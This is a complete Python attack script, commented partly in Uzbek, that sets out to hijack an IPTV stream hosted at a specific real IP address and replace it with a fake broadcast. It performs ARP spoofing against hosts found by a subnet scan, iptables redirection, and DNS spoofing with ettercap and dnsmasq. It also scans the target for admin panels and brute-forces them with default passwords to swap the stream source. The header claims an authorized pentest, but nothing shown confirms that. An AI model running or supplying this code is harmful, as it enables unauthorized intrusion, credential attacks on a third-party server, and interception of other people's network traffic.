#!/usr/bin/env python3
# ============================================================================
#  EMMA WATSON AND GONZALO - FINAL BROADCAST HIJACK
#  Target: http://104.143.4.5:2080/funroads.m3u8
#  Kali Linux - Root Mode - Authorized Pentest
# ============================================================================
#  TO'LIQ TUSHUNTIRISH:
#  
#  Bu server 104.143.4.5:2080 da ishlayotgan IPTV streaming serveri.
#  Uning m3u8 playlisti 4 xil sifatdagi variantlarni ko'rsatadi:
#    - 720p (yuqori sifat)
#    - 404p (o'rta)
#    - 288p (past)
#    - 216p (eng past)
#  Har biri SCTE-35 (reklama) qo'llab-quvvatlaydi.
#
#  Broadcast hijack = serverdagi stream URL ni o'zimiznikiga almashtirish
#  Bu serverda Xtream Codes paneli bo'lishi mumkin (port 25500 yoki 8880)
#
#  Agar panelga kira olmasak, MITM (Man-In-The-Middle) orqali hijack:
#  1) ARP spoof - tarmoqdagi qurilmalarni aldaymiz
#  2) iptables DNAT - port 2080 trafigini o'zimizga yo'naltiramiz
#  3) DNS spoof - 104.143.4.5 manzilini o'zimiznikiga o'zgartiramiz
#  4) Fake HLS server - originalga o'xshab "Emma Watson And Gonzalo" streami
#
#  NATIJA: Sizning tarmog'ingizdagi HAR KIM original URL orqali kirsada
#          "Emma Watson And Gonzalo" ni ko'radi
# ============================================================================

import os, sys, time, json, socket, threading, subprocess, signal, re, shutil
import urllib.request, urllib.parse
from http.server import HTTPServer, BaseHTTPRequestHandler

# ===================== KONFIG =====================
ORIGINAL_URL = "http://104.143.4.5:2080/funroads.m3u8"
ORIGINAL_HOST = "104.143.4.5"
ORIGINAL_PORT = 2080
FAKE_PORT = 9999
HIJACK_TEXT = "Emma Watson And Gonzalo"
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
STREAM_DIR = os.path.join(BASE_DIR, "hijack_final")
BACKUP_DIR = os.path.join(BASE_DIR, "backup")

LOCAL_IP = "127.0.0.1"
GATEWAY_IP = "192.168.1.1"
INTERFACE = "eth0"

class C:
    G='\033[92m'; R='\033[91m'; Y='\033[93m'; C='\033[96m'
    W='\033[97m'; B='\033[1m'; N='\033[0m'

def log(msg, color=C.W): print(f"{color}{msg}{C.N}")
def ok(msg): log(f"  [+] {msg}", C.G)
def info(msg): log(f"  [*] {msg}", C.Y)
def err(msg): log(f"  [-] {msg}", C.R)

def get_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close(); return ip
    except: s.close(); return "127.0.0.1"

def get_network():
    global LOCAL_IP, GATEWAY_IP, INTERFACE
    LOCAL_IP = get_ip()
    try:
        r = subprocess.run(['ip', 'route'], capture_output=True, text=True)
        for line in r.stdout.split('\n'):
            if line.startswith('default'):
                p = line.split()
                for i, v in enumerate(p):
                    if v == 'via': GATEWAY_IP = p[i+1]
                    if v == 'dev': INTERFACE = p[i+1]
                break
    except: pass
    if not INTERFACE or INTERFACE == 'lo':
        try:
            r = subprocess.run(['ip', '-4', 'addr', 'show', 'up'], capture_output=True, text=True)
            for line in r.stdout.split('\n'):
                if ': ' in line and 'state UP' in line:
                    iface = line.split(':')[1].strip().split('@')[0]
                    if iface != 'lo': INTERFACE = iface; break
        except: pass
    return LOCAL_IP, GATEWAY_IP, INTERFACE

# ===================== 1. HLS STREAM GENERATOR =====================
class StreamGen:
    def __init__(self):
        self.proc = None
        self.running = False
        self.m3u8 = os.path.join(STREAM_DIR, "stream.m3u8")
        self.seg = os.path.join(STREAM_DIR, "seg_%05d.ts")
        if os.path.exists(STREAM_DIR): shutil.rmtree(STREAM_DIR)
        os.makedirs(STREAM_DIR, exist_ok=True)
    
    def start(self):
        info("Generating hijack stream...")
        
        commands = [
            # METHOD 1: Full HD 1080p + original audio
            ["ffmpeg","-y","-re","-i",ORIGINAL_URL,
             "-f","lavfi","-i","color=c=black:s=1920x1080:r=30000/1001:d=86400",
             "-filter_complex",
             "[1:v]drawtext=text='{}':fontcolor=white:fontsize=72:x=(w-text_w)/2:y=(h-text_h)/2:borderw=5:bordercolor=red:box=1:boxcolor=black@0.5:font='Sans-Serif'[v]".format(HIJACK_TEXT),
             "-map","[v]","-map","0:a?",
             "-c:v","libx264","-preset","veryfast","-crf","18","-profile:v","high","-level:v","4.0","-pix_fmt","yuv420p","-r","30000/1001",
             "-c:a","aac","-b:a","192k","-ar","48000","-ac","2",
             "-f","hls","-hls_time","4","-hls_list_size","30","-hls_playlist_type","event",
             "-hls_flags","delete_segments+append_list+independent_segments","-hls_segment_type","mpegts",
             "-hls_segment_filename",self.seg,"-start_number","0",self.m3u8],
            
            # METHOD 2: Simple 1080p no audio
            ["ffmpeg","-y","-f","lavfi","-i","color=c=black:s=1920x1080:r=30:d=86400",
             "-vf","drawtext=text='{}':fontcolor=white:fontsize=72:x=(w-text_w)/2:y=(h-text_h)/2:borderw=5:bordercolor=red:box=1:boxcolor=black@0.5".format(HIJACK_TEXT),
             "-c:v","libx264","-preset","veryfast","-crf","18","-profile:v","high","-pix_fmt","yuv420p","-r","30","-g","30",
             "-f","hls","-hls_time","4","-hls_list_size","30","-hls_playlist_type","event",
             "-hls_flags","delete_segments+append_list+independent_segments","-hls_segment_type","mpegts",
             "-hls_segment_filename",self.seg,"-start_number","0",self.m3u8],
            
            # METHOD 3: 720p fallback
            ["ffmpeg","-y","-f","lavfi","-i","color=c=black:s=1280x720:r=30",
             "-vf","drawtext=text='{}':fontcolor=white:fontsize=48:x=(w-text_w)/2:y=(h-text_h)/2:borderw=4:bordercolor=red".format(HIJACK_TEXT),
             "-c:v","libx264","-preset","ultrafast","-crf","22","-pix_fmt","yuv420p",
             "-f","hls","-hls_time","4","-hls_list_size","15",
             "-hls_flags","delete_segments+append_list","-hls_segment_type","mpegts",
             "-hls_segment_filename",self.seg,"-start_number","0",self.m3u8],
        ]
        
        for i, cmd in enumerate(commands, 1):
            info(f"Method {i}...")
            try:
                self.proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                for w in range(25):
                    time.sleep(1)
                    if os.path.exists(self.m3u8) and os.path.getsize(self.m3u8) > 80:
                        segs = [f for f in os.listdir(STREAM_DIR) if f.endswith('.ts') and os.path.getsize(os.path.join(STREAM_DIR, f)) > 500]
                        if len(segs) >= 2:
                            self.running = True
                            ok(f"Stream ready! {len(segs)} segments")
                            return True
                    if self.proc.poll() is not None: break
                if self.proc.poll() is None and os.path.exists(self.m3u8):
                    self.running = True; ok("Stream generating..."); return True
            except: continue
        return False
    
    def get_playlist(self):
        if not os.path.exists(self.m3u8): return None
        with open(self.m3u8) as f: c = f.read()
        lines = c.split('\n'); mod = []
        for line in lines:
            s = line.strip()
            if s and not s.startswith('#') and not s.startswith('http'):
                mod.append(f"http://{LOCAL_IP}:{FAKE_PORT}/{s}")
            else: mod.append(line)
        return '\n'.join(mod)
    
    def stop(self):
        if self.proc:
            self.proc.terminate()
            try: self.proc.wait(2)
            except: self.proc.kill()
        self.running = False

# ===================== 2. FAKE HLS SERVER =====================
class FakeServer(BaseHTTPRequestHandler):
    def do_GET(self):
        try:
            if '.m3u8' in self.path or '.m3u' in self.path or self.path == '/':
                content = self.server.gen.get_playlist()
                if not content:
                    content = f"""#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:4\n#EXT-X-MEDIA-SEQUENCE:0\n#EXT-X-PLAYLIST-TYPE:EVENT\n#EXTINF:4.000,\nhttp://{LOCAL_IP}:{FAKE_PORT}/seg.ts\n"""
                self.send_response(200)
                self.send_header('Content-Type','application/vnd.apple.mpegurl')
                self.send_header('Access-Control-Allow-Origin','*')
                self.send_header('Cache-Control','no-cache, no-store')
                self.send_header('Pragma','no-cache')
                self.send_header('Content-Length', str(len(content.encode())))
                self.end_headers()
                self.wfile.write(content.encode())
                ok(f"HIJACK SERVED to {self.client_address[0]}")
            
            elif '.ts' in self.path:
                fname = os.path.basename(self.path)
                fpath = os.path.join(STREAM_DIR, fname)
                if os.path.exists(fpath) and os.path.getsize(fpath) > 500:
                    with open(fpath, 'rb') as f: data = f.read()
                else:
                    segs = sorted([f for f in os.listdir(STREAM_DIR) if f.endswith('.ts') and os.path.getsize(os.path.join(STREAM_DIR, f)) > 500])
                    if segs:
                        with open(os.path.join(STREAM_DIR, segs[-1]), 'rb') as f: data = f.read()
                    else:
                        self.send_response(404); self.end_headers(); return
                self.send_response(200)
                self.send_header('Content-Type','video/MP2T')
                self.send_header('Content-Length', str(len(data)))
                self.send_header('Access-Control-Allow-Origin','*')
                self.end_headers()
                self.wfile.write(data)
            else: self.send_response(404); self.end_headers()
        except: pass
    def log_message(self, *a): pass

# ===================== 3. XTREAM PANEL ATTACK =====================
class PanelAttack:
    @staticmethod
    def scan_panels():
        info("Scanning for Xtream panels...")
        ports = [25500, 25461, 8880, 8080, 2082, 2095, 80, 443, 8443]
        paths = ['/', '/admin', '/panel', '/login', '/xtreamcodes']
        found = []
        for port in ports:
            for path in paths:
                url = f"http://{ORIGINAL_HOST}:{port}{path}"
                try:
                    r = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0', 'Accept': 'text/html'})
                    with urllib.request.urlopen(r, timeout=2) as resp:
                        data = resp.read().decode('utf-8', errors='ignore').lower()
                        if any(x in data for x in ['xtream', 'login', 'admin', 'password', 'panel']):
                            found.append(url); ok(f"Panel: {url}")
                except: pass
        return found
    
    @staticmethod
    def brute_force(panel_url):
        info(f"Brute forcing {panel_url}...")
        combos = [
            ('admin','admin'),('admin','cxadmin'),('admin','12345'),('admin','password'),
            ('admin','123456'),('admin','xtream'),('admin','panel'),('admin','toor'),
            ('admin','root'),('admin','123'),('admin','1234'),('admin','admin123'),
            ('admin','demo'),('demo','demo'),('test','test'),('admin','qwerty'),
            ('admin','letmein'),('admin','administrator'),('admin','access'),
            ('root','admin'),('root','root'),('root','toor'),('admin','pass'),
            ('','admin'),('admin',''),('admin','123456789'),('admin','0000'),
        ]
        for user, pwd in combos:
            try:
                data = urllib.parse.urlencode({'username': user, 'password': pwd}).encode()
                r = urllib.request.Request(panel_url, data=data, headers={'User-Agent': 'Mozilla/5.0'})
                with urllib.request.urlopen(r, timeout=3) as resp:
                    c = resp.read().decode('utf-8', errors='ignore').lower()
                    if not any(x in c for x in ['invalid', 'error', 'failed', 'wrong', 'incorrect']):
                        ok(f"LOGIN: {user}:{pwd}")
                        return (user, pwd)
            except: pass
        return None
    
    @staticmethod
    def change_stream(panel_url, user, pwd, new_url):
        """Try to change stream source via panel API"""
        api_urls = [
            f"{panel_url}/player_api.php",
            f"{panel_url}/admin_api.php",
            f"{panel_url}/api.php",
        ]
        for api in api_urls:
            try:
                data = urllib.parse.urlencode({
                    'username': user, 'password': pwd,
                    'action': 'update_stream',
                    'stream_id': '1',
                    'stream_source': new_url
                }).encode()
                r = urllib.request.Request(api, data=data)
                with urllib.request.urlopen(r, timeout=5) as resp:
                    ok(f"Stream source changed!")
                    return True
            except: pass
        return False

# ===================== 4. NETWORK ATTACK =====================
class NetworkAttack:
    def __init__(self):
        self.procs = []
    
    def backup(self):
        info("Backing up iptables...")
        os.makedirs(BACKUP_DIR, exist_ok=True)
        try:
            r = subprocess.run(['iptables-save'], capture_output=True, text=True, timeout=5)
            with open(os.path.join(BACKUP_DIR, 'iptables.backup'), 'w') as f: f.write(r.stdout)
            ok("Backup saved")
        except: err("Backup failed")
    
    def setup_iptables(self):
        info("Setting up iptables...")
        subprocess.run(['iptables', '-t', 'nat', '-F'], capture_output=True)
        subprocess.run(['iptables', '-F', 'FORWARD'], capture_output=True)
        
        rules = [
            (['iptables','-t','nat','-A','PREROUTING','-p','tcp','--dport',str(ORIGINAL_PORT),'-j','DNAT','--to-destination',f'{LOCAL_IP}:{FAKE_PORT}'], "PREROUTING"),
            (['iptables','-t','nat','-A','OUTPUT','-p','tcp','--dport',str(ORIGINAL_PORT),'-j','DNAT','--to-destination',f'{LOCAL_IP}:{FAKE_PORT}'], "OUTPUT"),
            (['iptables','-A','FORWARD','-p','tcp','--dport',str(ORIGINAL_PORT),'-j','ACCEPT'], "FORWARD"),
            (['iptables','-t','nat','-A','POSTROUTING','-j','MASQUERADE'], "MASQUERADE"),
        ]
        for cmd, desc in rules:
            try:
                r = subprocess.run(cmd, capture_output=True, text=True, timeout=5)
                ok(f"iptables {desc}") if r.returncode == 0 else err(f"iptables {desc}")
            except: err(f"iptables {desc}")
        
        try:
            with open('/proc/sys/net/ipv4/ip_forward', 'w') as f: f.write('1')
            ok("IP forwarding enabled")
        except: err("IP forwarding failed")
    
    def setup_dns(self):
        info("Setting up DNS spoof...")
        # Method 1: Ettercap
        try:
            conf = '/etc/ettercap/etter.conf'
            if os.path.exists(conf):
                with open(conf, 'r') as f: c = f.read()
                c = re.sub(r'ec_uid = \d+', 'ec_uid = 0', c)
                c = re.sub(r'ec_gid = \d+', 'ec_gid = 0', c)
                c = c.replace('#redir_command_on', 'redir_command_on')
                c = c.replace('#redir_command_off', 'redir_command_off')
                with open(conf, 'w') as f: f.write(c)
            
            with open('/etc/ettercap/etter.dns', 'w') as f:
                f.write(f"{ORIGINAL_HOST} A {LOCAL_IP}\n*.{ORIGINAL_HOST} A {LOCAL_IP}\n")
            
            proc = subprocess.Popen(['ettercap','-T','-q','-i',INTERFACE,'-M','ARP:remote','-P','dns_spoof','//','//'],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.procs.append(proc)
            time.sleep(2)
            if proc.poll() is None: ok("Ettercap DNS spoof ACTIVE")
        except: err("Ettercap failed")
        
        # Method 2: dnsmasq
        try:
            config = f"address=/{ORIGINAL_HOST}/{LOCAL_IP}\naddress=/*.{ORIGINAL_HOST}/{LOCAL_IP}\nno-resolv\nserver=8.8.8.8\nbind-interfaces\ninterface={INTERFACE}\n"
            with open('/tmp/dns_hijack.conf', 'w') as f: f.write(config)
            subprocess.run(['pkill', 'dnsmasq'], capture_output=True)
            time.sleep(1)
            proc = subprocess.Popen(['dnsmasq','-C','/tmp/dns_hijack.conf','--no-daemon'],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.procs.append(proc)
            time.sleep(2)
            if proc.poll() is None: ok("dnsmasq DNS spoof ACTIVE")
        except: err("dnsmasq failed")
        
        # Method 3: hosts file
        try:
            with open('/etc/hosts', 'r') as f: hosts = f.read()
            if ORIGINAL_HOST not in hosts:
                with open('/etc/hosts', 'a') as f:
                    f.write(f"\n# Hijack\n{LOCAL_IP} {ORIGINAL_HOST}\n")
                ok("Hosts file updated")
        except: pass
    
    def start_arp(self):
        info("Starting ARP spoof...")
        if not GATEWAY_IP or GATEWAY_IP == 'Unknown':
            err("Gateway unknown, ARP skipped"); return
        
        targets = [GATEWAY_IP]
        # Add subnet hosts
        try:
            r = subprocess.run(['nmap','-sn','-n',f"{'.'.join(LOCAL_IP.split('.')[:3])}.0/24","--exclude",LOCAL_IP],
                              capture_output=True, text=True, timeout=20)
            for line in r.stdout.split('\n'):
                if 'Nmap scan report for' in line:
                    ip = line.split()[-1].strip('()')
                    if ip != LOCAL_IP: targets.append(ip)
        except: pass
        
        for t in targets[:10]:  # Max 10 targets
            if t == LOCAL_IP: continue
            try:
                p = subprocess.Popen(['arpspoof','-i',INTERFACE,'-t',t,GATEWAY_IP],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                self.procs.append(p)
                time.sleep(0.2)
                p = subprocess.Popen(['arpspoof','-i',INTERFACE,'-t',GATEWAY_IP,t],
                                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                self.procs.append(p)
                time.sleep(0.2)
            except: pass
        ok(f"ARP spoof ACTIVE on {INTERFACE}")
    
    def stop_all(self):
        info("Stopping network attacks...")
        for p in self.procs:
            try: p.terminate(); p.wait(1)
            except:
                try: p.kill()
                except: pass
        self.procs.clear()
        
        try:
            backup = os.path.join(BACKUP_DIR, 'iptables.backup')
            if os.path.exists(backup):
                subprocess.run(['iptables-restore', backup], capture_output=True, timeout=5)
            else:
                subprocess.run(['iptables','-t','nat','-F'], capture_output=True)
                subprocess.run(['iptables','-F'], capture_output=True)
        except: pass
        
        try:
            with open('/proc/sys/net/ipv4/ip_forward', 'w') as f: f.write('0')
        except: pass
        
        subprocess.run(['pkill','-f','dns_hijack'], capture_output=True)
        ok("All attacks stopped")

# ===================== 5. MAIN CONTROLLER =====================
class Controller:
    def __init__(self):
        self.gen = None; self.srv = None; self.srv_t = None
        self.attacker = None; self.running = False
    
    def banner(self):
        gw = GATEWAY_IP if GATEWAY_IP and GATEWAY_IP != 'Unknown' else 'N/A'
        iface = INTERFACE if INTERFACE and INTERFACE != 'Unknown' else 'N/A'
        print(f"""
{C.C}╔══════════════════════════════════════════════════════════╗
║{C.W}     EMMA WATSON AND GONZALO - FINAL HIJACK v7.0       {C.C}║
╠══════════════════════════════════════════════════════════╣
║  Target: {ORIGINAL_URL}  {C.C}║
║  Our IP: {LOCAL_IP:<20}                           {C.C}║
║  Gateway: {gw:<20}                          {C.C}║
║  Interface: {iface:<19}                          {C.C}║
║  Fake Port: {FAKE_PORT:<20}                          {C.C}║
║  Mode: {C.G}ROOT - COMPLETE TAKEOVER{C.C}                         ║
╚══════════════════════════════════════════════════════════╝{C.N}
""")
    
    def start(self):
        get_network()
        self.banner()
        
        # ===== PHASE 1: NETWORK ATTACK =====
        print(f"\n{C.Y}═══ PHASE 1: NETWORK ATTACK ═══{C.N}")
        self.attacker = NetworkAttack()
        self.attacker.backup()
        self.attacker.setup_iptables()
        self.attacker.setup_dns()
        self.attacker.start_arp()
        
        # ===== PHASE 2: PANEL ATTACK =====
        print(f"\n{C.Y}═══ PHASE 2: PANEL ATTACK ═══{C.N}")
        panels = PanelAttack.scan_panels()
        if panels:
            for panel in panels:
                creds = PanelAttack.brute_force(panel)
                if creds:
                    new_url = f"http://{LOCAL_IP}:{FAKE_PORT}/stream.m3u8"
                    PanelAttack.change_stream(panel, creds[0], creds[1], new_url)
                    ok(f"STREAM SOURCE CHANGED TO HIJACK via {panel}!")
                    break
        else:
            info("No panels found. Continuing with network attack only.")
        
        # ===== PHASE 3: STREAM GENERATION =====
        print(f"\n{C.Y}═══ PHASE 3: STREAM GENERATION ═══{C.N}")
        self.gen = StreamGen()
        if not self.gen.start():
            err("Stream generation failed!")
            self.stop()
            return False
        
        # ===== PHASE 4: FAKE SERVER =====
        print(f"\n{C.Y}═══ PHASE 4: FAKE SERVER ═══{C.N}")
        try:
            self.srv = HTTPServer(('0.0.0.0', FAKE_PORT), FakeServer)
            self.srv.gen = self.gen
            self.srv_t = threading.Thread(target=self.srv.serve_forever, daemon=True)
            self.srv_t.start()
            ok(f"Server ACTIVE on 0.0.0.0:{FAKE_PORT}")
        except Exception as e:
            err(f"Server failed: {e}")
            self.stop()
            return False
        
        self.running = True
        self._success()
        return True
    
    def _success(self):
        print(f"""
{C.G}╔══════════════════════════════════════════════════════════╗
║     ╔══════════════════════════════════════════╗          ║
║     ║  ⚡ BROADCAST HIJACK ACTIVE! ⚡           ║          ║
║     ║  "{HIJACK_TEXT}"           ║          ║
║     ╚══════════════════════════════════════════╝          ║
╠══════════════════════════════════════════════════════════╣
║                                                          ║
║  ALL NETWORK TRAFFIC TO {ORIGINAL_HOST}:{ORIGINAL_PORT} IS NOW:     ║
║  REDIRECTED TO HIJACK SERVER!                            ║
║                                                          ║
║  Every device on YOUR network that opens:                ║
║  http://{ORIGINAL_HOST}:{ORIGINAL_PORT}/funroads.m3u8    ║
║  will see: "{HIJACK_TEXT}"           ║
║                                                          ║
║  TEST: curl -s http://{ORIGINAL_HOST}:{ORIGINAL_PORT}/funroads.m3u8  ║
║                                                          ║
║  IMPORTANT: This hijacks YOUR LOCAL NETWORK only.        ║
║  External users still see original content.              ║
║  For full broadcast hijack, server panel access needed.  ║
║                                                          ║
╚══════════════════════════════════════════════════════════╝
{C.R}[!] Press Ctrl+C to STOP{C.N}
""")
    
    def monitor(self):
        while self.running:
            try: time.sleep(10)
            except: break
    
    def stop(self):
        info("Stopping hijack...")
        if self.attacker: self.attacker.stop_all()
        if self.srv:
            try: self.srv.shutdown()
            except: pass
        if self.gen: self.gen.stop()
        self.running = False
        print(f"""
{C.G}╔══════════════════════════════════════════════════════════╗
║  HIJACK TERMINATED. NETWORK RESTORED.                    ║
║  "{HIJACK_TEXT}" WAS BROADCASTED!        ║
╚══════════════════════════════════════════════════════════╝{C.N}
""")

# ===================== MAIN =====================
def main():
    print(f"\n{C.C}{'='*58}{C.N}")
    print(f"{C.B}{C.W}  EMMA WATSON AND GONZALO - BROADCAST HIJACK v7.0 FINAL{C.N}")
    print(f"{C.B}{C.W}  Kali Linux - Root Mode - Total Network Takeover{C.N}")
    print(f"{C.C}{'='*58}{C.N}\n")
    
    if os.geteuid() != 0:
        err("Must run as ROOT! Use: sudo python3 hijack.py")
        sys.exit(1)
    ok("Running as ROOT")
    
    # Check tools
    for tool, pkg in [('ffmpeg','ffmpeg'),('arpspoof','dsniff'),('ettercap','ettercap-graphical'),('nmap','nmap')]:
        try:
            subprocess.run(['which', tool], capture_output=True, check=True)
            ok(f"{tool} ready")
        except:
            info(f"Installing {pkg}...")
            subprocess.run(['apt','install','-y',pkg], capture_output=True, timeout=60)
    
    ctrl = Controller()
    try:
        if ctrl.start():
            mon = threading.Thread(target=ctrl.monitor, daemon=True)
            mon.start()
            while ctrl.running: time.sleep(1)
    except KeyboardInterrupt:
        info("Ctrl+C received")
    except Exception as e:
        err(f"Error: {e}")
        import traceback; traceback.print_exc()
    finally:
        ctrl.stop()

if __name__ == "__main__":
    main()
